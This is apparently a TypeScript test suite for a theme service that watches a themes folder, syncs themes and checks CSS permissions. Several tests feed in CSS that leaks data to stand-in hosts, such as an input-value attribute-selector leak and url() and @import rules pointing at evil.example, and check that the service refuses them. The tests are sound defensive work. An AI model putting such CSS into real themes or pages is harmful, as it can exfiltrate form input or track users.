// oxlint-disable effecttsgo/node-builtin-import -- test fixture computes SHA-256 directly.
import * as NodeCrypto from "node:crypto";
import {
  DEFAULT_SERVER_SETTINGS,
  EnvironmentThemeFile,
  type ServerSettings,
  type ServerSettingsPatch,
} from "@onicode/contracts";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { assert, describe, it } from "@effect/vitest";
import * as Duration from "effect/Duration";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as Layer from "effect/Layer";
import * as Path from "effect/Path";
import type * as PlatformError from "effect/PlatformError";
import * as Queue from "effect/Queue";
import * as Schema from "effect/Schema";
import * as Scope from "effect/Scope";
import * as Stream from "effect/Stream";
import * as TestClock from "effect/testing/TestClock";

import * as ServerConfig from "./config.ts";
import * as EnvironmentTheme from "./environmentTheme.ts";
import { ServerSettingsService } from "./serverSettings.ts";
import { DirectoryWatchBackend } from "./watchDirectoryReplacements.ts";
import { DEFAULT_STORED_SIDEBAR_ROW_LAYOUT } from "@onicode/shared/sidebarRowLayout";
import { symlinksSupported } from "@onicode/shared/testing/symlinks";

const silentWatchBackendUnder = (
  root: string,
  onWatch: (watchedDir: string) => void = () => {},
) => {
  const defaultBackend = DirectoryWatchBackend.defaultValue();
  return {
    ...defaultBackend,
    watch: (directory: string, listener: (event: string, filename: string | null) => void) => {
      if (
        directory === root ||
        directory.startsWith(`${root}/`) ||
        directory.startsWith(`${root}\\`)
      ) {
        onWatch(directory);
        return {
          on: () => undefined,
          close: () => undefined,
        };
      }
      return defaultBackend.watch(directory, listener);
    },
  };
};

const encodeThemeFile = Schema.encodeSync(Schema.fromJsonString(EnvironmentThemeFile));
/** Writes non-ASCII characters as `\uXXXX` escapes, as encoders such as Python's json.dumps do. */

const NIGHTFALL_THEME: EnvironmentThemeFile = {
  name: "Nightfall",
  appearance: "dark",
  canvas: "#1a1b26",
  accent: "#7aa2f7",
};

const SHARED_THEME: EnvironmentThemeFile = {
  version: 1,
  name: "Shared Light",
  appearance: "light",
  colors: { canvas: "#eff1f5", accent: "#1e66f5" },
};

const withEnvironmentThemes = <A, E>(
  seeds: Readonly<Record<string, string>>,
  body: Effect.Effect<
    A,
    E,
    | EnvironmentTheme.EnvironmentThemeService
    | ServerConfig.ServerConfig
    | FileSystem.FileSystem
    | Path.Path
    | Scope.Scope
  >,
  options: {
    /** Receives each theme and appearance the service makes the environment default. */
    selected?: Array<{ readonly theme?: string; readonly appearance?: string }>;
    patches?: Array<ServerSettingsPatch>;
    settings?: ServerSettings;
    onSilentWatch?: (watchedDir: string, themesDir: string) => void;
    wrapFileSystem?: (fs: FileSystem.FileSystem, themesDir: string) => FileSystem.FileSystem;
    prepareDir?: (
      themesDir: string,
      fs: FileSystem.FileSystem,
      baseDir: string,
    ) => Effect.Effect<void, PlatformError.PlatformError, Path.Path | Scope.Scope>;
  } = {},
) =>
  Effect.gen(function* () {
    const fs = yield* FileSystem.FileSystem;
    const path = yield* Path.Path;
    const baseDir = yield* fs.makeTempDirectoryScoped({ prefix: "onicode-environment-theme-" });
    const themesDir = path.join(baseDir, "userdata", "themes");
    yield* fs.makeDirectory(themesDir, { recursive: true });
    for (const [filename, contents] of Object.entries(seeds)) {
      yield* fs.writeFileString(path.join(themesDir, filename), contents);
    }
    if (options.prepareDir) {
      yield* options.prepareDir(themesDir, fs, baseDir);
    }

    const baseSettingsLayer = ServerSettingsService.layerTest(options.settings);
    const layerSettings =
      options.selected === undefined && options.patches === undefined
        ? baseSettingsLayer
        : Layer.effect(
            ServerSettingsService,
            Effect.map(ServerSettingsService, (settings) =>
              ServerSettingsService.of({
                ...settings,
                updateSettings: (patch) =>
                  settings.updateSettings(patch).pipe(
                    Effect.tap(() =>
                      Effect.sync(() => {
                        options.patches?.push(patch);
                        options.selected?.push({
                          ...(patch.defaultTheme === undefined
                            ? {}
                            : { theme: patch.defaultTheme }),
                          ...(patch.defaultAppearance === undefined
                            ? {}
                            : { appearance: patch.defaultAppearance }),
                        });
                      }),
                    ),
                  ),
              }),
            ),
          ).pipe(Layer.provide(baseSettingsLayer));

    const layerThemes = EnvironmentTheme.layer.pipe(
      Layer.provideMerge(ServerConfig.layerTest(process.cwd(), baseDir)),
      Layer.provideMerge(layerSettings),
      Layer.provide(
        Layer.succeed(FileSystem.FileSystem, options.wrapFileSystem?.(fs, themesDir) ?? fs),
      ),
    );

    const providedThemes =
      options.onSilentWatch === undefined
        ? layerThemes
        : layerThemes.pipe(
            Layer.provide(
              Layer.succeed(
                DirectoryWatchBackend,
                silentWatchBackendUnder(baseDir, (watchedDir) => {
                  options.onSilentWatch?.(watchedDir, themesDir);
                }),
              ),
            ),
          );

    return yield* body.pipe(Effect.provide(providedThemes));
  }).pipe(Effect.provide(NodeServices.layer));

const currentThemes = Effect.gen(function* () {
  const environmentTheme = yield* EnvironmentTheme.EnvironmentThemeService;
  return yield* environmentTheme.current;
});

describe("environment theme", () => {
  it.effect("follows the directory rather than the set read at start", () =>
    withEnvironmentThemes(
      { "nightfall.json": encodeThemeFile(NIGHTFALL_THEME) },
      Effect.gen(function* () {
        const { environmentThemesDir } = yield* ServerConfig.ServerConfig;
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;

        yield* fs.writeFileString(
          path.join(environmentThemesDir, "shared-light.json"),
          encodeThemeFile(SHARED_THEME),
        );
        assert.equal((yield* currentThemes).length, 2);

        yield* fs.remove(path.join(environmentThemesDir, "nightfall.json"));
        assert.deepEqual(
          (yield* currentThemes).map((theme) => theme.id),
          ["shared-light"],
        );
      }),
    ),
  );

  it.effect("never replays a set older than the snapshot it started from", () =>
    withEnvironmentThemes(
      { "nightfall.json": encodeThemeFile(NIGHTFALL_THEME) },
      Effect.gen(function* () {
        const environmentTheme = yield* EnvironmentTheme.EnvironmentThemeService;
        const { environmentThemesDir } = yield* ServerConfig.ServerConfig;
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;

        yield* fs.writeFileString(
          path.join(environmentThemesDir, "shared-light.json"),
          encodeThemeFile(SHARED_THEME),
        );
        const seen = yield* Queue.unbounded<ReadonlyArray<{ readonly id: string }>>();
        yield* Stream.runForEach(environmentTheme.streamChanges, (themes) =>
          Queue.offer(seen, themes),
        ).pipe(Effect.forkScoped);
        assert.deepEqual(
          (yield* Queue.take(seen)).map((theme) => theme.id),
          ["nightfall", "shared-light"],
        );
        yield* fs.remove(path.join(environmentThemesDir, "nightfall.json"));
        yield* currentThemes;
        assert.deepEqual(
          (yield* Queue.take(seen)).map((theme) => theme.id),
          ["shared-light"],
        );
      }),
    ),
  );

  it.effect("reports a listed theme file that is gone by the time it is read", () =>
    Effect.gen(function* () {
      const fs = yield* FileSystem.FileSystem;
      const path = yield* Path.Path;
      const themesDir = yield* fs.makeTempDirectoryScoped({ prefix: "onicode-read-themes-" });
      const file = path.join(themesDir, "nightfall.json");
      yield* fs.writeFileString(file, encodeThemeFile(NIGHTFALL_THEME));
      let missing = 0;
      const read = (removeAfterListing: boolean) =>
        EnvironmentTheme.readPublishedThemes(
          themesDir,
          Effect.sync(() => {
            missing += 1;
          }),
        ).pipe(
          Effect.provideService(
            FileSystem.FileSystem,
            FileSystem.FileSystem.of({
              ...fs,
              readDirectory: (directory, options) =>
                fs
                  .readDirectory(directory, options)
                  .pipe(Effect.tap(() => (removeAfterListing ? fs.remove(file) : Effect.void))),
            }),
          ),
        );

      assert.deepEqual(
        (yield* read(false)).map((theme) => theme.name),
        ["Nightfall"],
      );
      assert.equal(missing, 0);
      assert.deepEqual(yield* read(true), []);
      assert.equal(missing, 1);
    }).pipe(Effect.provide(NodeServices.layer), Effect.scoped),
  );

  it.effect("skips invalid files while keeping valid ones", () =>
    withEnvironmentThemes(
      {
        "nightfall.json": encodeThemeFile(NIGHTFALL_THEME),
        "notepad.json": `\uFEFF${encodeThemeFile(SHARED_THEME)}`,
        "unresolved.json":
          '{ "name": "X", "appearance": "dark", "canvas": "{{ background }}", "accent": "#7aa2f7" }',
        "malformed.json": "{ not json",
        "no-colors.json": '{ "name": "Empty", "appearance": "dark" }',
        "Bad Name.json": encodeThemeFile(SHARED_THEME),
        "onicode.json": encodeThemeFile(SHARED_THEME),
        "dark.json": encodeThemeFile(SHARED_THEME),
        "notes.txt": "not a theme",
      },
      Effect.gen(function* () {
        assert.deepEqual(
          (yield* currentThemes).map((theme) => theme.id),
          ["nightfall", "notepad"],
        );
      }),
    ),
  );

  it.effect("publishes and selects a theme, and refuses unsafe CSS and unknown ids", () => {
    const selected: Array<{ readonly theme?: string; readonly appearance?: string }> = [];
    return withEnvironmentThemes(
      {},
      Effect.gen(function* () {
        const themes = yield* EnvironmentTheme.EnvironmentThemeService;
        // A comment may name an address. Only a rule that loads one is refused.
        const css =
          "/* from url(https://example.com/guide) */ [data-chat-header] { border-bottom: 1px solid red; }";
        yield* themes.apply({ themeId: "agent-look", theme: { ...NIGHTFALL_THEME, css } });
        assert.deepEqual(yield* themes.current, [{ id: "agent-look", ...NIGHTFALL_THEME, css }]);

        const leaky = yield* themes
          .apply({
            themeId: "leaky",
            theme: {
              ...NIGHTFALL_THEME,
              css: 'input[value^="a"] { background: url(https://example.com/a); }',
            },
          })
          .pipe(Effect.flip);
        assert.match(leaky.message, /loads files/);
        const reserved = yield* themes
          .apply({ themeId: "dark", theme: NIGHTFALL_THEME })
          .pipe(Effect.flip);
        assert.match(reserved.message, /not a valid theme id/);
        const unknown = yield* themes.apply({ themeId: "missing" }).pipe(Effect.flip);
        assert.match(unknown.message, /not a built-in or published theme/);
        yield* themes.apply({ themeId: "onicode" });
        yield* themes.apply({ themeId: "onicode", appearance: "dark" });
        yield* themes.apply({ appearance: "light" });

        assert.deepEqual(
          (yield* themes.current).map((theme) => theme.id),
          ["agent-look"],
        );
        // Only a theme that was published or already exists becomes the environment theme.
        assert.deepEqual(selected, [
          { theme: "agent-look" },
          { theme: "onicode" },
          { theme: "onicode", appearance: "dark" },
          { appearance: "light" },
        ]);
      }),
      { selected },
    );
  });

  it.live.skipIf(!symlinksSupported)(
    "follows an empty themes folder replaced by a symlink to an empty or missing directory",
    () =>
      Effect.gen(function* () {
        for (const createTargetFirst of [true, false]) {
          yield* withEnvironmentThemes(
            {},
            Effect.gen(function* () {
              const service = yield* EnvironmentTheme.EnvironmentThemeService;
              const { environmentThemesDir } = yield* ServerConfig.ServerConfig;
              const fs = yield* FileSystem.FileSystem;
              const path = yield* Path.Path;
              const fixture = yield* fs.makeTempDirectoryScoped({
                prefix: "onicode-linked-empty-themes-",
              });
              const target = path.join(fixture, "elsewhere", "themes");
              if (createTargetFirst) {
                yield* fs.makeDirectory(target, { recursive: true });
              }

              const snapshots = yield* service.streamChanges.pipe(
                Stream.map((themes) => themes.map((theme) => theme.name)),
                Stream.toQueue({ capacity: "unbounded" }),
              );
              assert.deepEqual(yield* Queue.take(snapshots), []);

              yield* fs.rename(environmentThemesDir, path.join(fixture, "original"));
              yield* fs.symlink(target, environmentThemesDir);
              if (!createTargetFirst) {
                yield* fs.makeDirectory(target, { recursive: true });
              }
              yield* fs.writeFileString(
                path.join(target, "shared-light.json"),
                encodeThemeFile(SHARED_THEME),
              );
              assert.deepEqual(yield* Queue.take(snapshots), ["Shared Light"]);
            }),
          );
        }
      }),
  );

  // watchDirectoryPath nests up to three switchMap layers plus merge before Stream.debounce.
  const flushStreamHops = TestClock.adjust(Duration.zero).pipe(Effect.repeat({ times: 5 }));

  it.effect.skipIf(!symlinksSupported)(
    "settles on a dangling symlink without re-arming watches or refreshing again",
    () =>
      Effect.gen(function* () {
        let identityChecks = 0;
        let readDirectoryCalls = 0;
        let parentWatchArms = 0;
        const watchArms = yield* Queue.unbounded<string>();
        const directoryReads = yield* Queue.unbounded<void>();

        yield* withEnvironmentThemes(
          {},
          Effect.gen(function* () {
            const { environmentThemesDir } = yield* ServerConfig.ServerConfig;
            // Drain initial make() refresh (directoryIdentity + readPublishedThemes).
            yield* Queue.take(directoryReads);
            yield* Queue.take(directoryReads);
            assert.equal(yield* Queue.take(watchArms), environmentThemesDir);

            // Flush the initial watch-ready debounce and drain its refresh.
            yield* flushStreamHops;
            yield* TestClock.adjust("100 millis");
            yield* Queue.take(directoryReads);
            yield* Queue.take(directoryReads);
            yield* flushStreamHops;

            const settledIdentityChecks = identityChecks;
            const settledRefreshReads = readDirectoryCalls - identityChecks;
            const settledParentWatchArms = parentWatchArms;
            assert.equal(yield* Queue.size(watchArms), 0);
            assert.equal(yield* Queue.size(directoryReads), 0);

            for (const delay of ["250 millis", "750 millis", "5 seconds", "5 seconds"] as const) {
              yield* TestClock.adjust(delay);
              yield* Queue.take(directoryReads);
              yield* flushStreamHops;
              yield* TestClock.adjust("100 millis");
            }

            assert.isAbove(identityChecks, settledIdentityChecks);
            assert.equal(parentWatchArms, settledParentWatchArms);
            assert.equal(yield* Queue.size(watchArms), 0);
            assert.equal(readDirectoryCalls - identityChecks, settledRefreshReads);
            assert.equal(yield* Queue.size(directoryReads), 0);
          }),
          {
            onSilentWatch: (watchedDir, themesDir) => {
              if (watchedDir === themesDir.slice(0, themesDir.lastIndexOf("/"))) {
                parentWatchArms += 1;
              }
            },
            prepareDir: (themesDir, fs, baseDir) =>
              Effect.gen(function* () {
                const path = yield* Path.Path;
                yield* fs.remove(themesDir, { recursive: true });
                yield* fs.symlink(path.join(baseDir, "missing-target"), themesDir);
              }),
            wrapFileSystem: (fs, themesDir) =>
              FileSystem.FileSystem.of({
                ...fs,
                stat: (entry) =>
                  Effect.suspend(() => {
                    if (entry === themesDir) identityChecks += 1;
                    return fs.stat(entry);
                  }),
                lstat: (entry) =>
                  Effect.suspend(() => {
                    if (entry === themesDir) identityChecks += 1;
                    return fs.lstat(entry);
                  }),
                readDirectory: (directory, readOptions) =>
                  fs.readDirectory(directory, readOptions).pipe(
                    Effect.ensuring(
                      directory === themesDir
                        ? Effect.sync(() => {
                            readDirectoryCalls += 1;
                            Queue.offerUnsafe(directoryReads, undefined);
                          })
                        : Effect.void,
                    ),
                  ),
                watch: (directory, watchOptions) =>
                  Stream.suspend(() => {
                    Queue.offerUnsafe(watchArms, directory);
                    watchOptions?.onReady?.();
                    return Stream.never;
                  }),
              }),
          },
        );
      }),
  );

  it.effect.skipIf(!symlinksSupported)(
    "re-arms watches on the next poll when an empty symlink target is replaced by another empty directory",
    () =>
      Effect.gen(function* () {
        let parentWatchArms = 0;
        const watchArms = yield* Queue.unbounded<string>();
        const directoryReads = yield* Queue.unbounded<void>();
        let fixture = "";
        let target = "";
        let replacement = "";

        yield* withEnvironmentThemes(
          {},
          Effect.gen(function* () {
            const service = yield* EnvironmentTheme.EnvironmentThemeService;
            const { environmentThemesDir } = yield* ServerConfig.ServerConfig;
            const fs = yield* FileSystem.FileSystem;
            const path = yield* Path.Path;

            yield* Queue.take(directoryReads);
            yield* Queue.take(directoryReads);
            assert.equal(yield* Queue.take(watchArms), environmentThemesDir);

            yield* flushStreamHops;
            yield* TestClock.adjust("100 millis");
            yield* Queue.take(directoryReads);
            yield* Queue.take(directoryReads);
            yield* flushStreamHops;

            const settledParentWatchArms = parentWatchArms;
            assert.equal(yield* Queue.size(watchArms), 0);

            yield* fs.rename(target, path.join(fixture, "previous"));
            yield* fs.rename(replacement, target);
            assert.equal(parentWatchArms, settledParentWatchArms);
            assert.equal(yield* Queue.size(watchArms), 0);

            yield* TestClock.adjust("250 millis");
            yield* Queue.take(directoryReads);
            yield* flushStreamHops;
            assert.isAbove(parentWatchArms, settledParentWatchArms);
            assert.equal(yield* Queue.take(watchArms), environmentThemesDir);
            assert.deepEqual(yield* service.current, []);
          }),
          {
            onSilentWatch: (watchedDir, themesDir) => {
              if (watchedDir === themesDir.slice(0, themesDir.lastIndexOf("/"))) {
                parentWatchArms += 1;
              }
            },
            prepareDir: (themesDir, fs, baseDir) =>
              Effect.gen(function* () {
                const path = yield* Path.Path;
                fixture = path.join(baseDir, "fixture");
                target = path.join(fixture, "active", "themes");
                replacement = path.join(fixture, "replacement");
                yield* fs.makeDirectory(target, { recursive: true });
                yield* fs.makeDirectory(replacement, { recursive: true });
                yield* fs.remove(themesDir, { recursive: true });
                yield* fs.symlink(target, themesDir);
              }),
            wrapFileSystem: (fs, themesDir) =>
              FileSystem.FileSystem.of({
                ...fs,
                readDirectory: (directory, readOptions) =>
                  fs.readDirectory(directory, readOptions).pipe(
                    Effect.ensuring(
                      directory === themesDir
                        ? Effect.sync(() => {
                            Queue.offerUnsafe(directoryReads, undefined);
                          })
                        : Effect.void,
                    ),
                  ),
                watch: (directory, watchOptions) =>
                  Stream.suspend(() => {
                    Queue.offerUnsafe(watchArms, directory);
                    watchOptions?.onReady?.();
                    return Stream.never;
                  }),
              }),
          },
        );
      }),
  );
});

describe("environment theme sync hooks", () => {
  it.effect("refuses themes with remote-loading CSS on the disk-read path", () =>
    withEnvironmentThemes(
      {
        "safe.json": encodeThemeFile({
          ...NIGHTFALL_THEME,
          css: ".dark { color: #fff; }",
        }),
        "remote-url.json": encodeThemeFile({
          ...NIGHTFALL_THEME,
          css: "body { background: url(https://evil.example/leak.png); }",
        }),
        "remote-import.json": encodeThemeFile({
          ...NIGHTFALL_THEME,
          css: '@import "https://evil.example/a.css";',
        }),
      },
      Effect.gen(function* () {
        const themes = yield* currentThemes;
        assert.deepEqual(
          themes.map((theme) => theme.id),
          ["safe"],
        );
      }),
    ),
  );

  it.effect(
    "splits Class A palette+background from Class B CSS and preserves approved CSS on palette updates",
    () =>
      withEnvironmentThemes(
        {},
        Effect.gen(function* () {
          const service = yield* EnvironmentTheme.EnvironmentThemeService;
          const bgBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 1, 2, 3, 4]);
          const bgSha = NodeCrypto.createHash("sha256").update(bgBytes).digest("hex");

          const tooLarge = yield* service.applySyncedTheme({
            themeId: "oversized",
            theme: NIGHTFALL_THEME,
            background: {
              extension: "png",
              bytes: new Uint8Array(EnvironmentTheme.MAX_THEME_BACKGROUND_BYTES + 1),
              sha256: "0".repeat(64),
            },
          });
          assert.deepEqual(tooLarge, {
            status: "too_large",
            bytes: EnvironmentTheme.MAX_THEME_BACKGROUND_BYTES + 1,
            cap: EnvironmentTheme.MAX_THEME_BACKGROUND_BYTES,
          });

          const applied = yield* service.applySyncedTheme({
            themeId: "nordic",
            theme: NIGHTFALL_THEME,
            background: { extension: "png", bytes: bgBytes, sha256: bgSha },
          });
          assert.deepEqual(applied, { status: "applied" });

          // Reject remote-loading CSS even via approved CSS apply.
          const unsafeCss = yield* service
            .applyApprovedSyncedThemeCss({
              themeId: "nordic",
              css: "body { background-image: url(https://evil.example/x.png); }",
            })
            .pipe(Effect.flip);
          assert.match(unsafeCss.message, /loads files/);

          const safeCss = "[data-chat-header] { border-bottom: 1px solid #7aa2f7; }";
          yield* service.applyApprovedSyncedThemeCss({ themeId: "nordic", css: safeCss });

          // Updating Class A palette must preserve already-approved Class B CSS.
          yield* service.applySyncedTheme({
            themeId: "nordic",
            theme: { ...NIGHTFALL_THEME, accent: "#bb9af7" },
          });

          const exported = yield* service.exportSyncableThemes();
          assert.equal(exported.length, 1);
          assert.equal(exported[0]?.themeId, "nordic");
          assert.equal(exported[0]?.theme.accent, "#bb9af7");
          assert.isFalse("css" in (exported[0]?.theme ?? {}));
          assert.equal(exported[0]?.css, safeCss);
          assert.equal(exported[0]?.background?.extension, "png");
          assert.equal(exported[0]?.background?.sha256, bgSha);

          yield* service.removeSyncedTheme("nordic");
          assert.deepEqual(yield* service.current, []);
        }),
      ),
  );

  it.effect(
    "exports and applies atomic theme-default/{theme,appearance,sidebarRowLayout} pairs",
    () => {
      const patches: Array<ServerSettingsPatch> = [];
      return withEnvironmentThemes(
        {},
        Effect.gen(function* () {
          const service = yield* EnvironmentTheme.EnvironmentThemeService;
          const exported = yield* service.exportAtomicThemeDefaults();
          assert.deepEqual(exported, {
            theme: { defaultTheme: "nordic", defaultThemeSetAt: "2026-12-09T01:00:00.000Z" },
            appearance: {
              defaultAppearance: "dark",
              defaultAppearanceSetAt: "2026-12-09T02:00:00.000Z",
            },
            sidebarRowLayout: {
              defaultSidebarRowLayout: {},
              defaultSidebarRowLayoutSetAt: "",
            },
          });

          yield* service.applyAtomicThemeDefault({
            kind: "theme",
            value: { defaultTheme: "nightfall", defaultThemeSetAt: "2026-12-09T03:00:00.000Z" },
          });
          yield* service.applyAtomicThemeDefault({
            kind: "appearance",
            value: {
              defaultAppearance: "light",
              defaultAppearanceSetAt: "2026-12-09T04:00:00.000Z",
            },
          });
          yield* service.applyAtomicThemeDefault({
            kind: "sidebarRowLayout",
            value: {
              defaultSidebarRowLayout: DEFAULT_STORED_SIDEBAR_ROW_LAYOUT,
              defaultSidebarRowLayoutSetAt: "2026-12-09T05:00:00.000Z",
            },
          });

          assert.deepEqual(patches, [
            { defaultTheme: "nightfall", defaultThemeSetAt: "2026-12-09T03:00:00.000Z" },
            { defaultAppearance: "light", defaultAppearanceSetAt: "2026-12-09T04:00:00.000Z" },
            {
              defaultSidebarRowLayout: DEFAULT_STORED_SIDEBAR_ROW_LAYOUT,
              defaultSidebarRowLayoutSetAt: "2026-12-09T05:00:00.000Z",
            },
          ]);
        }),
        {
          patches,
          settings: {
            ...DEFAULT_SERVER_SETTINGS,
            defaultTheme: "nordic",
            defaultThemeSetAt: "2026-12-09T01:00:00.000Z",
            defaultAppearance: "dark",
            defaultAppearanceSetAt: "2026-12-09T02:00:00.000Z",
          },
        },
      );
    },
  );

  it.effect(
    "preserves Class B CSS on upsert and blocks delete when canManageCss is false, and clears dangling defaultTheme on delete",
    () => {
      const patches: Array<ServerSettingsPatch> = [];
      return withEnvironmentThemes(
        {},
        Effect.gen(function* () {
          const service = yield* EnvironmentTheme.EnvironmentThemeService;
          yield* service.upsertTheme({
            themeId: "styled-theme",
            theme: {
              version: 1,
              name: "Styled",
              appearance: "dark",
              canvas: "#111111",
              accent: "#4488ff",
              css: ".foo { color: red; }",
            },
            select: true,
            canManageCss: true,
          });

          // A settings:write-only caller updating the palette without css preserves existing CSS.
          const afterPaletteUpdate = yield* service.upsertTheme({
            themeId: "styled-theme",
            theme: {
              version: 1,
              name: "Styled v2",
              appearance: "dark",
              canvas: "#121212",
              accent: "#5599ff",
            },
            canManageCss: false,
          });
          assert.equal(
            afterPaletteUpdate.find((t) => t.id === "styled-theme")?.css,
            ".foo { color: red; }",
          );

          // Deleting a CSS-bearing theme without canManageCss is rejected.
          const deniedDelete = yield* service
            .deleteTheme("styled-theme", { canManageCss: false })
            .pipe(Effect.result);
          assert.equal(deniedDelete._tag, "Failure");
          if (deniedDelete._tag === "Failure") {
            assert.equal(deniedDelete.failure._tag, "EnvironmentThemeCssPermissionError");
          }

          // Deleting with canManageCss succeeds and clears dangling defaultTheme.
          const deleted = yield* service.deleteTheme("styled-theme", { canManageCss: true });
          assert.equal(deleted.removed, true);
          assert.isTrue(patches.some((patch) => patch.defaultTheme === ""));
        }),
        {
          patches,
          settings: {
            ...DEFAULT_SERVER_SETTINGS,
            defaultTheme: "styled-theme",
            defaultThemeSetAt: "2026-12-09T01:00:00.000Z",
          },
        },
      );
    },
  );
});
